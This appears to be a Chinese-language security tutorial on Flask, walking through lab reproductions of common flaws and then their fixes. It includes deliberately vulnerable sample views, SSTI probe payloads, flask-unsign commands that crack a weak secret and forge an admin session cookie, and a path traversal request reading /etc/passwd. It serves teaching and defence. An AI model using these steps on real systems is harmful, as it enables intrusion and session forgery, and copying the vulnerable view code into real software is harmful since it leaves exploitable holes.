Flask 安全
========================================

本节导学
----------------------------------------
Flask 是微框架，安全边界大多落在扩展与开发者习惯上：模板渲染、会话签名、调试器三处最容易出问题，而且每一处都能直接升级为代码执行。
学完这一节，你能判断一个 Flask 应用的三处关键点——模板来自文件还是字符串、密钥是否可猜、调试器是否关闭——并各复现一次。
前置知识：模板引擎的行为见 ``language/framework/django`` 的模板相关小节；会话与 Cookie 见 ``network/http``。

框架请求链
----------------------------------------
- 入口：WSGI 服务器把请求交给 ``app``，``before_request`` 钩子按注册顺序执行，这里常放统一鉴权
- 路由匹配：``app.url_map`` 按规则与转换器匹配，``<path:name>`` 会接受带斜杠的路径，是路径穿越的高发点
- 视图：普通函数或类视图，``request`` 对象在这里被读取
- 蓝图：``Blueprint`` 自己的一套钩子，迁移视图到蓝图时容易漏掉鉴权装饰器
- 模板：``render_template`` 读文件并渲染，``render_template_string`` 直接编译字符串，两者安全性差别极大
- 会话：``session`` 是签名 Cookie，内容可读但不可改，安全性完全依赖 ``SECRET_KEY``
- 响应：``after_request`` 逆序执行，安全响应头通常在这里补

判据：一段 Flask 代码是否安全，看三件事——鉴权在不在钩子里、模板是不是来自文件、路径参数有没有规范化。三者任一失守就有具体漏洞可讲。

常见配置错误
----------------------------------------
- ``app.run(debug=True)`` 带上生产：打开 Werkzeug 交互式调试器，异常页可直接执行 Python
- ``SECRET_KEY`` 用默认值、短字符串或写在仓库里：等于把会话签名权交出去，可以离线伪造任意 session
- ``render_template_string`` 接收用户输入：直接构成服务端模板注入
- ``send_file`` 与 ``send_from_directory`` 的参数来自请求而未规范化：路径穿越
- 蓝图与视图逐个补装饰器：漏一个就是一个匿名可访问的接口
- 上传目录与模板目录、静态目录重叠：上传即被渲染或直接可下载

前置准备
----------------------------------------
- 起环境：``python -m venv venv``，``pip install flask``，写一个 ``app.py``
- 最小应用：一个 ``/`` 返回字符串，一个 ``/hello`` 读 ``request.args``
- 起服务：``flask run --host 0.0.0.0 --port PORT``
- 会话观察：登录后取 ``Set-Cookie`` 里的 ``session``，用 base64 解开看结构

第一步：复现模板注入
----------------------------------------
::

    @app.route('/greet')
    def greet():
        name = request.args.get('name', 'world')
        return render_template_string('<h1>Hello ' + name + '</h1>')

请求：``http://TARGET/greet?name={{7*7}}``

应看到：页面显示 ``Hello 49``。判读要点：表达式被求值就是 SSTI，不是 XSS；接下来按 ``{{config}}``、``{{self.__class__}}``、``{{''.__class__.__mro__}}`` 逐层找可用对象。同一份代码若改成 ``render_template('greet.html', name=name)`` 则不会求值。

第二步：复现会话伪造
----------------------------------------
Flask 的 session 是 zlib 压缩后 base64 的紧凑格式，签名用 ``SECRET_KEY``。
::

    # 取出 Cookie 后解码（前两段是 base64 与压缩数据）
    flask-unsign --decode --cookie 'SESSION_COOKIE'

    # 用字典离线跑弱密钥
    flask-unsign --unsign --cookie 'SESSION_COOKIE' --wordlist WORDLIST

    # 拿到密钥后签名一个新会话
    flask-unsign --sign --cookie '{"admin": true}' --secret 'TOKEN'

应看到：第二条打印出匹配到的密钥；第三条产出一个可用的新 Cookie。判读要点：把新 Cookie 塞进浏览器后 ``session['admin']`` 为真，说明鉴权完全建立在"密钥没泄露"这一前提上。

第三步：确认调试器控制台
----------------------------------------
::

    @app.route('/boom')
    def boom():
        return 1 / 0

应看到：``debug=True`` 时返回带 traceback 的页面，点击右侧控制台图标出现 PIN 输入框；``debug=False`` 时只有 500。判读要点：控制台 PIN 由机器标识、用户名、模块路径推导，这些信息泄露就可能算出 PIN，因此生产环境必须彻底关闭调试。

第四步：复现下载接口的路径穿越
----------------------------------------
::

    @app.route('/download')
    def download():
        name = request.args.get('name')
        return send_file(os.path.join('/srv/files', name))

请求：``http://TARGET/download?name=../../../../etc/passwd``

应看到：返回 ``/etc/passwd``。判读要点：``os.path.join`` 遇到绝对路径会丢弃前缀，``send_from_directory`` 内部有防护，但目录本身可控时同样危险。

第五步：检查鉴权是否真的覆盖全部路由
----------------------------------------
::

    # 列出全部规则与端点
    flask routes

    # 逐个端点验证是否需要登录
    for p in $(flask routes | awk '{print $2}'); do curl -s -o /dev/null -w "$p %{http_code}\n" http://TARGET$p; done

应看到：应该 302 或 401 的路径返回 200，说明该端点没挂鉴权。判读要点：``before_request`` 里按 ``request.endpoint`` 白名单放行最稳，逐视图加装饰器一定会漏。

修复
----------------------------------------
- 关闭调试：不用 ``app.run``，改由 gunicorn 或 uwsgi 承载；确认 ``FLASK_DEBUG`` 与配置里的 ``DEBUG`` 都为空或 False
- 密钥管理：``SECRET_KEY`` 从环境变量或密钥服务读取，长度足够并定期轮换，同时明确旧会话失效策略
- 模板：只用 ``render_template`` 传上下文变量，禁止把用户输入拼进模板源码；需要富文本时先清洗
- 会话与 Cookie：``SESSION_COOKIE_SECURE``、``SESSION_COOKIE_HTTPONLY``、``SESSION_COOKIE_SAMESITE`` 全开
- 路径：下载与上传都用 ``send_from_directory`` 加白名单文件名，或先 ``Path.resolve()`` 再判断是否在基目录内
- 鉴权：统一在 ``before_request`` 做，公开端点显式列出；对象级权限单独判断，不能只看"已登录"
- 上传：目录与代码目录分离，Web 服务器禁止解析上传目录中的脚本
- 响应头：``after_request`` 补 ``X-Content-Type-Options``、``X-Frame-Options``、``Content-Security-Policy``

参考链接
----------------------------------------
- `Flask: 配置与安全 <https://flask.palletsprojects.com/en/stable/config/>`_
- `Flask: 快速上手与调试模式 <https://flask.palletsprojects.com/en/stable/quickstart/>`_
- `Jinja: 沙箱与安全模型 <https://jinja.palletsprojects.com/en/stable/sandbox/>`_
- `OWASP: 服务端模板注入 <https://owasp.org/www-community/attacks/Server_Side_Template_Injection>`_